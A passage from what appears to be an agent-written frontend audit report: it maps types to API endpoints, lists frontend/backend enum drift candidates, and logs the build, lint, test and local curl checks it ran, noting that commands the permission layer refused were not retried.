| `RunSnapshot`, `RunEvent`, `RunStatus`, `NodeStatus`, `RunEventName` | `GET /runs/{id}`, `GET /runs/{id}/events` (SSE), `POST /runs/{id}/cancel` |
| `CheatSheet`, `RevisionSheet`, `PracticeSheet`, `PracticeQuestion`, `Solution`, `MaterialSummary`, `StudyMaterial<T>`, `PracticeGrade` | `GET/POST /lessons/{id}/materials`, `GET .../materials/{kind}`, `POST .../materials/practice_sheet/grade` |
| `LessonDocument`, `LessonMedia`, `RepairError`, `LessonVersion`, `LessonSection`, `LessonPageContent` | `GET /lessons/{id}/document`, `POST /lessons/{id}/repair`, `GET /lessons/{id}/versions`, `POST .../versions/{n}/restore`, `GET /media/{id}` |
| `LearnerTest`, `LearnerTestQuestion`, `AttemptStarted`, `AnswerSaved`, `AttemptSubmitted`, `AttemptSummary`, `AttemptHistory`, `TrendPoint`, `ScoreCard`, `QuestionResult`, `TestSubmission`, `RevisitLink`, `AttemptStatus`, `ScoreBand`, `TestStatus`, `TestScore` | `GET /lessons/{id}/test`, `POST .../test/attempts`, `PUT .../answers/{q}`, `POST .../submit`, `GET .../attempts[/{id}]`, `POST .../regrade` |
| `QuizSummary`, `QuizDetail`, `QuizSourceRow`, `Calibration`, `CalibrationQuestion`, `QuizRecommendations`, `ConceptLink`, `QuizAttempt`, `QuizSubmitted`, `QuizCreateRequest`, `QuizSourceRequest`, `QuizLevelRequest`, `TopicTraits`, `QuizStage`, `LevelMode`, `QuizQuestionType` | `/quick-quizzes` (list, create, detail, delete), `/topic-traits`, `/{id}/calibration[/answer]`, `/{id}/attempts[...]`, `/{id}/create-lesson` |
| `Balance`, wallet, notices, quote, transactions, streak, plans (`lib/credits/types.ts`) | `GET /credits/balance`, `/wallet`, `/notices`, `POST /credits/quote`, `GET /credits/retry-quote`, `/transactions`, `/streak`, `POST /streak/repair`, `GET /credits/plans` |
| `Order`, gateways, order request (`lib/payments/*`) | `GET /payments/gateways`, `POST/GET /payments/orders[/{id}]` |
| `RunRow`, `RunDetail`, `ConsoleOverview`, `ConsoleUsage`, `ConsoleHealth`, `Attention`, `ConsoleProvider`, `ConsoleModel`, `ModelPrice`, `NodeRouting`, `RoutingBinding`, `RoutingProfile`, `ProfilePreview`, `ConsoleFlowSettings`, `ConsoleLearner`, `LearnerPage`, `AuditEntry`, `Money`, and the credits/payments/sign-in/testimonials console types in `lib/console-credits/**`, `console-signin/**`, `console-testimonials/**` | `/console/*` (44 endpoints; F2d, F2e to enumerate) |

String unions duplicated between frontend and backend (drift candidates): `Stage`, `Route`, `Entry`, `Intent`, `Origin`, `LevelSource`, `Band`, `QuestionType`, `QuestionDifficulty`, `AttemptStatus`, `RunStatus`, `NodeStatus`, `QuizStage`, `EducationLevel`, `LearningPreference`, `Goal`, `MaterialKind`, `ConsoleGraph`, `RunTrigger`, error codes in `AuthErrors` (`invalid_credentials`, `invalid_code`, `captcha_failed`, `verification_required`, `finish_expired`, `session_expired` unhandled) and `insufficient_credits`.

## 7. Commands run

- `git rev-parse audit-baseline-2026-11-21 HEAD`; `git diff --stat audit-baseline-2026-11-21 HEAD -- frontend` (empty).
- In a scratchpad copy (`rsync` of `frontend/` minus `node_modules`, `.next`; `node_modules` symlinked): `bunx next typegen`; `node_modules/.bin/tsc --noEmit` (exit 0); `node_modules/.bin/eslint -f json .` (0 problems); `bun test <21 files>` (251 pass); `NEXT_TELEMETRY_DISABLED=1 next build` (Turbopack: failed on the symlink, no output of value) and `next build --webpack` (exit 0); `next start -p 7398` against a local echo upstream on 127.0.0.1:7399 with `curl` for the redirect and path-traversal checks, both processes stopped by PID afterwards (ports 7398 and 7399 verified free).
- `bun run docs/audit/2026-11-21/F2a/redirect-proof.ts` (pure functions, nothing written); `bun -e` of `PlainText.of`; `node -e` of `new URL()` behaviour for the dot-segment values.
- Greps for `any`, `eslint-disable`, `Idempotency`, `session_expired`, `sessionStorage|localStorage`, `Lesson Crafter`, dependency imports, importers of each slice file; reads of `backend/accounts/cookies.py`, `views.py` (Refresh, Logout, Forgot), `settings.py` password validators.
- Refused by the permission layer and not retried: `npx --yes knip`, and a broad `pkill`; no workaround attempted.
- No secret values read or printed; `.env` not opened; no data left the machine (`NEXT_TELEMETRY_DISABLED=1`; the only outbound attempt was `next/font/google`'s own font download during the build, which failed in the sandbox).
